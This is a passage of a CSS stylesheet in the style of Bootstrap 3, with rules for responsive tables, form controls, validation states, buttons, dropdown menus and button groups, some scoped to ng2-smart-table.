    .table-hover>tbody>tr:hover>.danger,
    .table-hover>tbody>tr>td.danger:hover,
    .table-hover>tbody>tr>th.danger:hover {
      background-color: #ebcccc
    }

    .table-responsive {
      min-height: .01%;
      overflow-x: auto
    }

    @media screen and (max-width:767px) {
      .table-responsive {
        width: 100%;
        margin-bottom: 16.5px;
        overflow-y: hidden;
        -ms-overflow-style: -ms-autohiding-scrollbar;
        border: 1px solid #ddd
      }

      .table-responsive>.table,
      ng2-smart-table .table-responsive>table {
        margin-bottom: 0
      }

      .table-responsive>.table>tbody>tr>td,
      .table-responsive>.table>tbody>tr>th,
      .table-responsive>.table>tfoot>tr>td,
      .table-responsive>.table>tfoot>tr>th,
      .table-responsive>.table>thead>tr>td,
      .table-responsive>.table>thead>tr>th,
      ng2-smart-table .table-responsive>table>tbody>tr>td,
      ng2-smart-table .table-responsive>table>tbody>tr>th,
      ng2-smart-table .table-responsive>table>tfoot>tr>td,
      ng2-smart-table .table-responsive>table>tfoot>tr>th,
      ng2-smart-table .table-responsive>table>thead>tr>td,
      ng2-smart-table .table-responsive>table>thead>tr>th {
        white-space: nowrap
      }

      .table-responsive>.table-bordered {
        border: 0
      }

      .table-responsive>.table-bordered>tbody>tr>td:first-child,
      .table-responsive>.table-bordered>tbody>tr>th:first-child,
      .table-responsive>.table-bordered>tfoot>tr>td:first-child,
      .table-responsive>.table-bordered>tfoot>tr>th:first-child,
      .table-responsive>.table-bordered>thead>tr>td:first-child,
      .table-responsive>.table-bordered>thead>tr>th:first-child {
        border-left: 0
      }

      .table-responsive>.table-bordered>tbody>tr>td:last-child,
      .table-responsive>.table-bordered>tbody>tr>th:last-child,
      .table-responsive>.table-bordered>tfoot>tr>td:last-child,
      .table-responsive>.table-bordered>tfoot>tr>th:last-child,
      .table-responsive>.table-bordered>thead>tr>td:last-child,
      .table-responsive>.table-bordered>thead>tr>th:last-child {
        border-right: 0
      }

      .table-responsive>.table-bordered>tbody>tr:last-child>td,
      .table-responsive>.table-bordered>tbody>tr:last-child>th,
      .table-responsive>.table-bordered>tfoot>tr:last-child>td,
      .table-responsive>.table-bordered>tfoot>tr:last-child>th {
        border-bottom: 0
      }
    }

    fieldset {
      min-width: 0;
      padding: 0;
      margin: 0;
      border: 0
    }

    legend {
      display: block;
      width: 100%;
      padding: 0;
      margin-bottom: 22px;
      font-size: 24px;
      line-height: inherit;
      color: #333;
      border: 0;
      border-bottom: 1px solid #e5e5e5
    }

    label {
      display: inline-block;
      max-width: 100%;
      margin-bottom: 5px;
      font-weight: 700
    }

    input[type=search] {
      -webkit-appearance: textfield;
      box-sizing: content-box;
      box-sizing: border-box;
      -webkit-appearance: none;
      -moz-appearance: none;
      appearance: none
    }

    input[type=checkbox],
    input[type=radio] {
      margin: 4px 0 0;
      margin-top: 1px\9;
      line-height: normal
    }

    fieldset[disabled] input[type=checkbox],
    fieldset[disabled] input[type=radio],
    input[type=checkbox].disabled,
    input[type=checkbox][disabled],
    input[type=radio].disabled,
    input[type=radio][disabled] {
      cursor: not-allowed
    }

    input[type=file] {
      display: block
    }

    input[type=range] {
      display: block;
      width: 100%
    }

    select[multiple],
    select[size] {
      height: auto
    }

    input[type=checkbox]:focus,
    input[type=file]:focus,
    input[type=radio]:focus {
      outline: -webkit-focus-ring-color auto 5px;
      outline-offset: -2px
    }

    output {
      display: block;
      padding-top: 7px;
      font-size: 16px;
      line-height: 1.42857143;
      color: #555
    }

    .form-control {
      display: block;
      width: 100%;
      padding: 6px 12px;
      line-height: 1.42857143;
      background-image: none;
      box-shadow: inset 0 1px 1px rgba(0, 0, 0, .075);
      transition: border-color ease-in-out .15s, box-shadow ease-in-out .15s
    }

    .form-control:focus {
      border-color: #66afe9;
      outline: 0;
      box-shadow: inset 0 1px 1px rgba(0, 0, 0, .075), 0 0 8px rgba(102, 175, 233, .6)
    }

    .form-control::-moz-placeholder {
      color: #999;
      opacity: 1
    }

    .form-control:-ms-input-placeholder {
      color: #999
    }

    .form-control::-webkit-input-placeholder {
      color: #999
    }

    .form-control::-ms-expand {
      background-color: transparent;
      border: 0
    }

    .form-control[disabled],
    .form-control[readonly],
    fieldset[disabled] .form-control {
      background-color: #eee;
      opacity: 1
    }

    .form-control[disabled],
    fieldset[disabled] .form-control {
      cursor: not-allowed
    }

    textarea.form-control {
      height: auto
    }

    @media screen and (-webkit-min-device-pixel-ratio:0) {

      input[type=date].form-control,
      input[type=datetime-local].form-control,
      input[type=month].form-control,
      input[type=time].form-control {
        line-height: 36px
      }

      .input-group-sm input[type=date],
      .input-group-sm input[type=datetime-local],
      .input-group-sm input[type=month],
      .input-group-sm input[type=time],
      .input-group-sm>.input-group-btn>input.btn[type=date],
      .input-group-sm>.input-group-btn>input.btn[type=datetime-local],
      .input-group-sm>.input-group-btn>input.btn[type=month],
      .input-group-sm>.input-group-btn>input.btn[type=time],
      .input-group-sm>input.form-control[type=date],
      .input-group-sm>input.form-control[type=datetime-local],
      .input-group-sm>input.form-control[type=month],
      .input-group-sm>input.form-control[type=time],
      .input-group-sm>input.input-group-addon[type=date],
      .input-group-sm>input.input-group-addon[type=datetime-local],
      .input-group-sm>input.input-group-addon[type=month],
      .input-group-sm>input.input-group-addon[type=time],
      input[type=date].input-sm,
      input[type=datetime-local].input-sm,
      input[type=month].input-sm,
      input[type=time].input-sm {
        line-height: 33px
      }

      .input-group-lg input[type=date],
      .input-group-lg input[type=datetime-local],
      .input-group-lg input[type=month],
      .input-group-lg input[type=time],
      .input-group-lg>.input-group-btn>input.btn[type=date],
      .input-group-lg>.input-group-btn>input.btn[type=datetime-local],
      .input-group-lg>.input-group-btn>input.btn[type=month],
      .input-group-lg>.input-group-btn>input.btn[type=time],
      .input-group-lg>input.form-control[type=date],
      .input-group-lg>input.form-control[type=datetime-local],
      .input-group-lg>input.form-control[type=month],
      .input-group-lg>input.form-control[type=time],
      .input-group-lg>input.input-group-addon[type=date],
      .input-group-lg>input.input-group-addon[type=datetime-local],
      .input-group-lg>input.input-group-addon[type=month],
      .input-group-lg>input.input-group-addon[type=time],
      input[type=date].input-lg,
      input[type=datetime-local].input-lg,
      input[type=month].input-lg,
      input[type=time].input-lg {
        line-height: 49px
      }
    }

    .checkbox,
    .radio {
      position: relative;
      display: block;
      margin-top: 10px;
      margin-bottom: 10px
    }

    .checkbox.disabled label,
    .radio.disabled label,
    fieldset[disabled] .checkbox label,
    fieldset[disabled] .radio label {
      cursor: not-allowed
    }

    .checkbox label,
    .radio label {
      min-height: 22px;
      padding-left: 20px;
      margin-bottom: 0;
      font-weight: 400;
      cursor: pointer
    }

    .checkbox input[type=checkbox],
    .checkbox-inline input[type=checkbox],
    .radio input[type=radio],
    .radio-inline input[type=radio] {
      position: absolute;
      margin-top: 4px\9;
      margin-left: -20px
    }

    .checkbox+.checkbox,
    .radio+.radio {
      margin-top: -5px
    }

    .checkbox-inline,
    .radio-inline {
      position: relative;
      display: inline-block;
      padding-left: 20px;
      margin-bottom: 0;
      font-weight: 400;
      vertical-align: middle;
      cursor: pointer
    }

    .checkbox-inline.disabled,
    .radio-inline.disabled,
    fieldset[disabled] .checkbox-inline,
    fieldset[disabled] .radio-inline {
      cursor: not-allowed
    }

    .checkbox-inline+.checkbox-inline,
    .radio-inline+.radio-inline {
      margin-top: 0;
      margin-left: 10px
    }

    .form-control-static {
      min-height: 38px;
      padding-top: 7px;
      padding-bottom: 7px;
      margin-bottom: 0
    }

    .form-control-static.input-lg,
    .form-control-static.input-sm,
    .input-group-lg>.form-control-static.form-control,
    .input-group-lg>.form-control-static.input-group-addon,
    .input-group-lg>.input-group-btn>.form-control-static.btn,
    .input-group-sm>.form-control-static.form-control,
    .input-group-sm>.form-control-static.input-group-addon,
    .input-group-sm>.input-group-btn>.form-control-static.btn {
      padding-right: 0;
      padding-left: 0
    }

    .input-group-sm>.form-control,
    .input-group-sm>.input-group-addon,
    .input-group-sm>.input-group-btn>.btn,
    .input-sm {
      height: 33px;
      padding: 5px 10px;
      font-size: 14px;
      line-height: 1.5;
      border-radius: 3px
    }

    .input-group-sm>.input-group-btn>select.btn,
    .input-group-sm>select.form-control,
    .input-group-sm>select.input-group-addon,
    select.input-sm {
      height: 33px;
      line-height: 33px
    }

    .input-group-sm>.input-group-btn>select.btn[multiple],
    .input-group-sm>.input-group-btn>textarea.btn,
    .input-group-sm>select.form-control[multiple],
    .input-group-sm>select.input-group-addon[multiple],
    .input-group-sm>textarea.form-control,
    .input-group-sm>textarea.input-group-addon,
    select[multiple].input-sm,
    textarea.input-sm {
      height: auto
    }

    .form-group-sm .form-control {
      height: 33px;
      padding: 5px 10px;
      font-size: 14px;
      line-height: 1.5;
      border-radius: 3px
    }

    .form-group-sm select.form-control {
      height: 33px;
      line-height: 33px
    }

    .form-group-sm select[multiple].form-control,
    .form-group-sm textarea.form-control {
      height: auto
    }

    .form-group-sm .form-control-static {
      height: 33px;
      min-height: 36px;
      padding: 6px 10px;
      font-size: 14px;
      line-height: 1.5
    }

    .input-group-lg>.form-control,
    .input-group-lg>.input-group-addon,
    .input-group-lg>.input-group-btn>.btn,
    .input-lg {
      height: 49px;
      padding: 10px 16px;
      font-size: 20px;
      line-height: 1.3333333;
      border-radius: 6px
    }

    .input-group-lg>.input-group-btn>select.btn,
    .input-group-lg>select.form-control,
    .input-group-lg>select.input-group-addon,
    select.input-lg {
      height: 49px;
      line-height: 49px
    }

    .input-group-lg>.input-group-btn>select.btn[multiple],
    .input-group-lg>.input-group-btn>textarea.btn,
    .input-group-lg>select.form-control[multiple],
    .input-group-lg>select.input-group-addon[multiple],
    .input-group-lg>textarea.form-control,
    .input-group-lg>textarea.input-group-addon,
    select[multiple].input-lg,
    textarea.input-lg {
      height: auto
    }

    .form-group-lg .form-control {
      height: 49px;
      padding: 10px 16px;
      font-size: 20px;
      line-height: 1.3333333;
      border-radius: 6px
    }

    .form-group-lg select.form-control {
      height: 49px;
      line-height: 49px
    }

    .form-group-lg select[multiple].form-control,
    .form-group-lg textarea.form-control {
      height: auto
    }

    .form-group-lg .form-control-static {
      height: 49px;
      min-height: 42px;
      padding: 11px 16px;
      font-size: 20px;
      line-height: 1.3333333
    }

    .has-feedback {
      position: relative
    }

    .has-feedback .form-control {
      padding-right: 45px
    }

    .form-control-feedback {
      position: absolute;
      top: 0;
      right: 0;
      z-index: 2;
      display: block;
      width: 36px;
      height: 36px;
      line-height: 36px;
      text-align: center;
      pointer-events: none
    }

    .form-group-lg .form-control+.form-control-feedback,
    .input-group-lg+.form-control-feedback,
    .input-group-lg>.form-control+.form-control-feedback,
    .input-group-lg>.input-group-addon+.form-control-feedback,
    .input-group-lg>.input-group-btn>.btn+.form-control-feedback,
    .input-lg+.form-control-feedback {
      width: 49px;
      height: 49px;
      line-height: 49px
    }

    .form-group-sm .form-control+.form-control-feedback,
    .input-group-sm+.form-control-feedback,
    .input-group-sm>.form-control+.form-control-feedback,
    .input-group-sm>.input-group-addon+.form-control-feedback,
    .input-group-sm>.input-group-btn>.btn+.form-control-feedback,
    .input-sm+.form-control-feedback {
      width: 33px;
      height: 33px;
      line-height: 33px
    }

    .has-success .checkbox,
    .has-success .checkbox-inline,
    .has-success .control-label,
    .has-success .help-block,
    .has-success .radio,
    .has-success .radio-inline,
    .has-success.checkbox label,
    .has-success.checkbox-inline label,
    .has-success.radio label,
    .has-success.radio-inline label {
      color: #3c763d
    }

    .has-success .form-control {
      border-color: #3c763d;
      box-shadow: inset 0 1px 1px rgba(0, 0, 0, .075)
    }

    .has-success .form-control:focus {
      border-color: #2b542c;
      box-shadow: inset 0 1px 1px rgba(0, 0, 0, .075), 0 0 6px #67b168
    }

    .has-success .input-group-addon {
      color: #3c763d;
      background-color: #dff0d8;
      border-color: #3c763d
    }

    .has-success .form-control-feedback {
      color: #3c763d
    }

    .has-warning .checkbox,
    .has-warning .checkbox-inline,
    .has-warning .control-label,
    .has-warning .help-block,
    .has-warning .radio,
    .has-warning .radio-inline,
    .has-warning.checkbox label,
    .has-warning.checkbox-inline label,
    .has-warning.radio label,
    .has-warning.radio-inline label {
      color: #8a6d3b
    }

    .has-warning .form-control {
      border-color: #8a6d3b;
      box-shadow: inset 0 1px 1px rgba(0, 0, 0, .075)
    }

    .has-warning .form-control:focus {
      border-color: #66512c;
      box-shadow: inset 0 1px 1px rgba(0, 0, 0, .075), 0 0 6px #c0a16b
    }

    .has-warning .input-group-addon {
      color: #8a6d3b;
      background-color: #fcf8e3;
      border-color: #8a6d3b
    }

    .has-warning .form-control-feedback {
      color: #8a6d3b
    }

    .has-error .checkbox,
    .has-error .checkbox-inline,
    .has-error .control-label,
    .has-error .help-block,
    .has-error .radio,
    .has-error .radio-inline,
    .has-error.checkbox label,
    .has-error.checkbox-inline label,
    .has-error.radio label,
    .has-error.radio-inline label {
      color: #a94442
    }

    .has-error .form-control {
      border-color: #a94442;
      box-shadow: inset 0 1px 1px rgba(0, 0, 0, .075)
    }

    .has-error .form-control:focus {
      border-color: #843534;
      box-shadow: inset 0 1px 1px rgba(0, 0, 0, .075), 0 0 6px #ce8483
    }

    .has-error .input-group-addon {
      color: #a94442;
      background-color: #f2dede;
      border-color: #a94442
    }

    .has-error .form-control-feedback {
      color: #a94442
    }

    .has-feedback label~.form-control-feedback {
      top: 27px
    }

    .has-feedback label.sr-only~.form-control-feedback {
      top: 0
    }

    .help-block {
      display: block;
      margin-top: 5px;
      margin-bottom: 10px;
      color: #737373
    }

    .form-horizontal .checkbox,
    .form-horizontal .checkbox-inline,
    .form-horizontal .radio,
    .form-horizontal .radio-inline {
      padding-top: 7px;
      margin-top: 0;
      margin-bottom: 0
    }

    .form-horizontal .checkbox,
    .form-horizontal .radio {
      min-height: 29px
    }

    .form-horizontal .form-group {
      margin-right: -15px;
      margin-left: -15px
    }

    .form-horizontal .form-group:after,
    .form-horizontal .form-group:before {
      display: table;
      content: " "
    }

    .form-horizontal .form-group:after {
      clear: both
    }

    .form-horizontal .has-feedback .form-control-feedback {
      right: 15px
    }

    @media (min-width:768px) {
      .form-inline .form-group {
        display: inline-block;
        margin-bottom: 0;
        vertical-align: middle
      }

      .form-inline .form-control {
        display: inline-block;
        width: auto;
        vertical-align: middle
      }

      .form-inline .form-control-static {
        display: inline-block
      }

      .form-inline .input-group {
        display: inline-table;
        vertical-align: middle
      }

      .form-inline .input-group .form-control,
      .form-inline .input-group .input-group-addon,
      .form-inline .input-group .input-group-btn {
        width: auto
      }

      .form-inline .input-group>.form-control {
        width: 100%
      }

      .form-inline .control-label {
        margin-bottom: 0;
        vertical-align: middle
      }

      .form-inline .checkbox,
      .form-inline .radio {
        display: inline-block;
        margin-top: 0;
        margin-bottom: 0;
        vertical-align: middle
      }

      .form-inline .checkbox label,
      .form-inline .radio label {
        padding-left: 0
      }

      .form-inline .checkbox input[type=checkbox],
      .form-inline .radio input[type=radio] {
        position: relative;
        margin-left: 0
      }

      .form-inline .has-feedback .form-control-feedback {
        top: 0
      }

      .form-horizontal .control-label {
        padding-top: 7px;
        margin-bottom: 0;
        text-align: right
      }

      .form-horizontal .form-group-lg .control-label {
        padding-top: 11px;
        font-size: 20px
      }

      .form-horizontal .form-group-sm .control-label {
        padding-top: 6px;
        font-size: 14px
      }
    }

    .btn {
      display: inline-block;
      margin-bottom: 0;
      font-weight: 400;
      text-align: center;
      white-space: nowrap;
      vertical-align: middle;
      touch-action: manipulation;
      cursor: pointer;
      background-image: none;
      border: 1px solid transparent;
      padding: 6px 12px;
      font-size: 16px;
      line-height: 1.42857143;
      border-radius: 4px;
      -webkit-user-select: none;
      -moz-user-select: none;
      -ms-user-select: none;
      user-select: none
    }

    .btn.active.focus,
    .btn.active:focus,
    .btn.focus,
    .btn:active.focus,
    .btn:active:focus,
    .btn:focus {
      outline: -webkit-focus-ring-color auto 5px;
      outline-offset: -2px
    }

    .btn.focus,
    .btn:focus,
    .btn:hover {
      color: #333;
      text-decoration: none
    }

    .btn.active,
    .btn:active {
      background-image: none;
      outline: 0;
      box-shadow: inset 0 3px 5px rgba(0, 0, 0, .125)
    }

    .btn.disabled,
    .btn[disabled],
    fieldset[disabled] .btn {
      cursor: not-allowed;
      filter: alpha(opacity=65);
      opacity: .65;
      box-shadow: none
    }

    a.btn.disabled,
    fieldset[disabled] a.btn {
      pointer-events: none
    }

    .btn-default {
      color: #333;
      background-color: #fff;
      border-color: #ccc
    }

    .btn-default.focus,
    .btn-default:focus {
      color: #333;
      background-color: #e6e5e5;
      border-color: #8c8c8c
    }

    .btn-default:hover {
      color: #333;
      background-color: #e6e5e5;
      border-color: #adadad
    }

    .btn-default.active,
    .btn-default:active,
    .open>.btn-default.dropdown-toggle {
      color: #333;
      background-color: #e6e5e5;
      background-image: none;
      border-color: #adadad
    }

    .btn-default.active.focus,
    .btn-default.active:focus,
    .btn-default.active:hover,
    .btn-default:active.focus,
    .btn-default:active:focus,
    .btn-default:active:hover,
    .open>.btn-default.dropdown-toggle.focus,
    .open>.btn-default.dropdown-toggle:focus,
    .open>.btn-default.dropdown-toggle:hover {
      color: #333;
      background-color: #d4d4d4;
      border-color: #8c8c8c
    }

    .btn-default.disabled.focus,
    .btn-default.disabled:focus,
    .btn-default.disabled:hover,
    .btn-default[disabled].focus,
    .btn-default[disabled]:focus,
    .btn-default[disabled]:hover,
    fieldset[disabled] .btn-default.focus,
    fieldset[disabled] .btn-default:focus,
    fieldset[disabled] .btn-default:hover {
      background-color: #fff;
      border-color: #ccc
    }

    .btn-default .badge {
      color: #fff;
      background-color: #333
    }

    .btn-primary {
      color: #fff;
      background-color: #337ab7;
      border-color: #2e6da4
    }

    .btn-primary.focus,
    .btn-primary:focus {
      color: #fff;
      background-color: #286090;
      border-color: #122b40
    }

    .btn-primary:hover {
      color: #fff;
      background-color: #286090;
      border-color: #204d74
    }

    .btn-primary.active,
    .btn-primary:active,
    .open>.btn-primary.dropdown-toggle {
      color: #fff;
      background-color: #286090;
      background-image: none;
      border-color: #204d74
    }

    .btn-primary.active.focus,
    .btn-primary.active:focus,
    .btn-primary.active:hover,
    .btn-primary:active.focus,
    .btn-primary:active:focus,
    .btn-primary:active:hover,
    .open>.btn-primary.dropdown-toggle.focus,
    .open>.btn-primary.dropdown-toggle:focus,
    .open>.btn-primary.dropdown-toggle:hover {
      color: #fff;
      background-color: #204d74;
      border-color: #122b40
    }

    .btn-primary.disabled.focus,
    .btn-primary.disabled:focus,
    .btn-primary.disabled:hover,
    .btn-primary[disabled].focus,
    .btn-primary[disabled]:focus,
    .btn-primary[disabled]:hover,
    fieldset[disabled] .btn-primary.focus,
    fieldset[disabled] .btn-primary:focus,
    fieldset[disabled] .btn-primary:hover {
      background-color: #337ab7;
      border-color: #2e6da4
    }

    .btn-primary .badge {
      color: #337ab7;
      background-color: #fff
    }

    .btn-success {
      color: #fff;
      background-color: #5cb85c;
      border-color: #4cae4c
    }

    .btn-success.focus,
    .btn-success:focus {
      color: #fff;
      background-color: #449d44;
      border-color: #255625
    }

    .btn-success:hover {
      color: #fff;
      background-color: #449d44;
      border-color: #398439
    }

    .btn-success.active,
    .btn-success:active,
    .open>.btn-success.dropdown-toggle {
      color: #fff;
      background-color: #449d44;
      background-image: none;
      border-color: #398439
    }

    .btn-success.active.focus,
    .btn-success.active:focus,
    .btn-success.active:hover,
    .btn-success:active.focus,
    .btn-success:active:focus,
    .btn-success:active:hover,
    .open>.btn-success.dropdown-toggle.focus,
    .open>.btn-success.dropdown-toggle:focus,
    .open>.btn-success.dropdown-toggle:hover {
      color: #fff;
      background-color: #398439;
      border-color: #255625
    }

    .btn-success.disabled.focus,
    .btn-success.disabled:focus,
    .btn-success.disabled:hover,
    .btn-success[disabled].focus,
    .btn-success[disabled]:focus,
    .btn-success[disabled]:hover,
    fieldset[disabled] .btn-success.focus,
    fieldset[disabled] .btn-success:focus,
    fieldset[disabled] .btn-success:hover {
      background-color: #5cb85c;
      border-color: #4cae4c
    }

    .btn-success .badge {
      color: #5cb85c;
      background-color: #fff
    }

    .btn-info {
      color: #fff;
      background-color: #5bc0de;
      border-color: #46b8da
    }

    .btn-info.focus,
    .btn-info:focus {
      color: #fff;
      background-color: #31b0d5;
      border-color: #1b6d85
    }

    .btn-info:hover {
      color: #fff;
      background-color: #31b0d5;
      border-color: #269abc
    }

    .btn-info.active,
    .btn-info:active,
    .open>.btn-info.dropdown-toggle {
      color: #fff;
      background-color: #31b0d5;
      background-image: none;
      border-color: #269abc
    }

    .btn-info.active.focus,
    .btn-info.active:focus,
    .btn-info.active:hover,
    .btn-info:active.focus,
    .btn-info:active:focus,
    .btn-info:active:hover,
    .open>.btn-info.dropdown-toggle.focus,
    .open>.btn-info.dropdown-toggle:focus,
    .open>.btn-info.dropdown-toggle:hover {
      color: #fff;
      background-color: #269abc;
      border-color: #1b6d85
    }

    .btn-info.disabled.focus,
    .btn-info.disabled:focus,
    .btn-info.disabled:hover,
    .btn-info[disabled].focus,
    .btn-info[disabled]:focus,
    .btn-info[disabled]:hover,
    fieldset[disabled] .btn-info.focus,
    fieldset[disabled] .btn-info:focus,
    fieldset[disabled] .btn-info:hover {
      background-color: #5bc0de;
      border-color: #46b8da
    }

    .btn-info .badge {
      color: #5bc0de;
      background-color: #fff
    }

    .btn-warning {
      color: #fff;
      background-color: #f0ad4e;
      border-color: #eea236
    }

    .btn-warning.focus,
    .btn-warning:focus {
      color: #fff;
      background-color: #ec971f;
      border-color: #985f0d
    }

    .btn-warning:hover {
      color: #fff;
      background-color: #ec971f;
      border-color: #d58512
    }

    .btn-warning.active,
    .btn-warning:active,
    .open>.btn-warning.dropdown-toggle {
      color: #fff;
      background-color: #ec971f;
      background-image: none;
      border-color: #d58512
    }

    .btn-warning.active.focus,
    .btn-warning.active:focus,
    .btn-warning.active:hover,
    .btn-warning:active.focus,
    .btn-warning:active:focus,
    .btn-warning:active:hover,
    .open>.btn-warning.dropdown-toggle.focus,
    .open>.btn-warning.dropdown-toggle:focus,
    .open>.btn-warning.dropdown-toggle:hover {
      color: #fff;
      background-color: #d58512;
      border-color: #985f0d
    }

    .btn-warning.disabled.focus,
    .btn-warning.disabled:focus,
    .btn-warning.disabled:hover,
    .btn-warning[disabled].focus,
    .btn-warning[disabled]:focus,
    .btn-warning[disabled]:hover,
    fieldset[disabled] .btn-warning.focus,
    fieldset[disabled] .btn-warning:focus,
    fieldset[disabled] .btn-warning:hover {
      background-color: #f0ad4e;
      border-color: #eea236
    }

    .btn-warning .badge {
      color: #f0ad4e;
      background-color: #fff
    }

    .btn-danger {
      color: #fff;
      background-color: #d9534f;
      border-color: #d43f3a
    }

    .btn-danger.focus,
    .btn-danger:focus {
      color: #fff;
      background-color: #c9302c;
      border-color: #761c19
    }

    .btn-danger:hover {
      color: #fff;
      background-color: #c9302c;
      border-color: #ac2925
    }

    .btn-danger.active,
    .btn-danger:active,
    .open>.btn-danger.dropdown-toggle {
      color: #fff;
      background-color: #c9302c;
      background-image: none;
      border-color: #ac2925
    }

    .btn-danger.active.focus,
    .btn-danger.active:focus,
    .btn-danger.active:hover,
    .btn-danger:active.focus,
    .btn-danger:active:focus,
    .btn-danger:active:hover,
    .open>.btn-danger.dropdown-toggle.focus,
    .open>.btn-danger.dropdown-toggle:focus,
    .open>.btn-danger.dropdown-toggle:hover {
      color: #fff;
      background-color: #ac2925;
      border-color: #761c19
    }

    .btn-danger.disabled.focus,
    .btn-danger.disabled:focus,
    .btn-danger.disabled:hover,
    .btn-danger[disabled].focus,
    .btn-danger[disabled]:focus,
    .btn-danger[disabled]:hover,
    fieldset[disabled] .btn-danger.focus,
    fieldset[disabled] .btn-danger:focus,
    fieldset[disabled] .btn-danger:hover {
      background-color: #d9534f;
      border-color: #d43f3a
    }

    .btn-danger .badge {
      color: #d9534f;
      background-color: #fff
    }

    .btn-link {
      font-weight: 400;
      color: #337ab7;
      border-radius: 0
    }

    .btn-link,
    .btn-link.active,
    .btn-link:active,
    .btn-link[disabled],
    fieldset[disabled] .btn-link {
      background-color: transparent;
      box-shadow: none
    }

    .btn-link,
    .btn-link:active,
    .btn-link:focus,
    .btn-link:hover {
      border-color: transparent
    }

    .btn-link:focus,
    .btn-link:hover {
      color: #23527c;
      text-decoration: underline;
      background-color: transparent
    }

    .btn-link[disabled]:focus,
    .btn-link[disabled]:hover,
    fieldset[disabled] .btn-link:focus,
    fieldset[disabled] .btn-link:hover {
      color: #777;
      text-decoration: none
    }

    .btn-group-lg>.btn,
    .btn-lg {
      padding: 10px 16px;
      font-size: 20px;
      line-height: 1.3333333;
      border-radius: 6px
    }

    .btn-group-sm>.btn,
    .btn-sm {
      padding: 5px 10px;
      font-size: 14px;
      line-height: 1.5;
      border-radius: 3px
    }

    .btn-group-xs>.btn,
    .btn-xs {
      padding: 1px 5px;
      font-size: 14px;
      line-height: 1.5;
      border-radius: 3px
    }

    .btn-block {
      display: block;
      width: 100%
    }

    .btn-block+.btn-block {
      margin-top: 5px
    }

    input[type=button].btn-block,
    input[type=reset].btn-block,
    input[type=submit].btn-block {
      width: 100%
    }

    .fade {
      opacity: 0;
      transition: opacity .15s linear
    }

    .fade.in {
      opacity: 1
    }

    .collapse {
      display: none
    }

    .collapse.in {
      display: block
    }

    tr.collapse.in {
      display: table-row
    }

    tbody.collapse.in {
      display: table-row-group
    }

    .collapsing {
      position: relative;
      height: 0;
      overflow: hidden;
      transition-property: height, visibility;
      transition-duration: .35s;
      transition-timing-function: ease
    }

    .caret {
      display: inline-block;
      width: 0;
      height: 0;
      margin-left: 2px;
      vertical-align: middle;
      border-top: 4px dashed;
      border-top: 4px solid\9;
      border-right: 4px solid transparent;
      border-left: 4px solid transparent
    }

    .dropdown,
    .dropup {
      position: relative
    }

    .dropdown-toggle:focus {
      outline: 0
    }

    .dropdown-menu {
      position: absolute;
      top: 100%;
      left: 0;
      z-index: 1000;
      display: none;
      float: left;
      min-width: 160px;
      padding: 5px 0;
      margin: 2px 0 0;
      font-size: 16px;
      text-align: left;
      list-style: none;
      background-color: #fff;
      background-clip: padding-box;
      border: 1px solid rgba(0, 0, 0, .15);
      border-radius: 4px;
      box-shadow: 0 6px 12px rgba(0, 0, 0, .175)
    }

    .dropdown-menu.pull-right {
      right: 0;
      left: auto
    }

    .dropdown-menu .divider {
      height: 1px;
      margin: 10px 0;
      overflow: hidden;
      background-color: #e5e5e5
    }

    .dropdown-menu>li>a {
      display: block;
      padding: 3px 20px;
      clear: both;
      font-weight: 400;
      line-height: 1.42857143;
      color: #333;
      white-space: nowrap
    }

    .dropdown-menu>li>a:focus,
    .dropdown-menu>li>a:hover {
      color: #262626;
      text-decoration: none;
      background-color: #f5f5f5
    }

    .dropdown-menu>.active>a,
    .dropdown-menu>.active>a:focus,
    .dropdown-menu>.active>a:hover {
      color: #fff;
      text-decoration: none;
      background-color: #337ab7;
      outline: 0
    }

    .dropdown-menu>.disabled>a,
    .dropdown-menu>.disabled>a:focus,
    .dropdown-menu>.disabled>a:hover {
      color: #777
    }

    .dropdown-menu>.disabled>a:focus,
    .dropdown-menu>.disabled>a:hover {
      text-decoration: none;
      cursor: not-allowed;
      background-color: transparent;
      background-image: none;
      filter: progid:DXImageTransform.Microsoft.gradient(enabled=false)
    }

    .open>.dropdown-menu {
      display: block
    }

    .open>a {
      outline: 0
    }

    .dropdown-menu-right {
      right: 0;
      left: auto
    }

    .dropdown-menu-left {
      right: auto;
      left: 0
    }

    .dropdown-header {
      display: block;
      padding: 3px 20px;
      font-size: 14px;
      line-height: 1.42857143;
      color: #777;
      white-space: nowrap
    }

    .dropdown-backdrop {
      position: fixed;
      top: 0;
      right: 0;
      bottom: 0;
      left: 0;
      z-index: 990
    }

    .pull-right>.dropdown-menu {
      right: 0;
      left: auto
    }

    .dropup .caret,
    .navbar-fixed-bottom .dropdown .caret {
      content: "";
      border-top: 0;
      border-bottom: 4px dashed;
      border-bottom: 4px solid\9
    }

    .dropup .dropdown-menu,
    .navbar-fixed-bottom .dropdown .dropdown-menu {
      top: auto;
      bottom: 100%;
      margin-bottom: 2px
    }

    .btn-group,
    .btn-group-vertical {
      position: relative;
      display: inline-block;
      vertical-align: middle
    }

    .btn-group-vertical>.btn,
    .btn-group>.btn {
      position: relative;
      float: left
    }

    .btn-group-vertical>.btn.active,
    .btn-group-vertical>.btn:active,
    .btn-group-vertical>.btn:focus,
    .btn-group-vertical>.btn:hover,
    .btn-group>.btn.active,
    .btn-group>.btn:active,
    .btn-group>.btn:focus,
    .btn-group>.btn:hover {
      z-index: 2
    }

    .btn-group .btn+.btn,
    .btn-group .btn+.btn-group,
    .btn-group .btn-group+.btn,
    .btn-group .btn-group+.btn-group {
      margin-left: -1px
    }

    .btn-toolbar {
      margin-left: -5px
    }

    .btn-toolbar:after,
    .btn-toolbar:before {
      display: table;
      content: " "
    }

    .btn-toolbar:after {
      clear: both
    }

    .btn-toolbar .btn,
    .btn-toolbar .btn-group,
    .btn-toolbar .input-group {
      float: left
    }

    .btn-toolbar>.btn,
    .btn-toolbar>.btn-group,
    .btn-toolbar>.input-group {
      margin-left: 5px
    }

    .btn-group>.btn:not(:first-child):not(:last-child):not(.dropdown-toggle) {
      border-radius: 0
    }

    .btn-group>.btn:first-child {
      margin-left: 0
    }

    .btn-group>.btn:first-child:not(:last-child):not(.dropdown-toggle) {
      border-top-right-radius: 0;
      border-bottom-right-radius: 0
    }

    .btn-group>.btn:last-child:not(:first-child),
    .btn-group>.dropdown-toggle:not(:first-child) {
      border-top-left-radius: 0;
      border-bottom-left-radius: 0
    }

    .btn-group>.btn-group {
      float: left
    }

    .btn-group>.btn-group:not(:first-child):not(:last-child)>.btn {
      border-radius: 0
    }

    .btn-group>.btn-group:first-child:not(:last-child)>.btn:last-child,
    .btn-group>.btn-group:first-child:not(:last-child)>.dropdown-toggle {
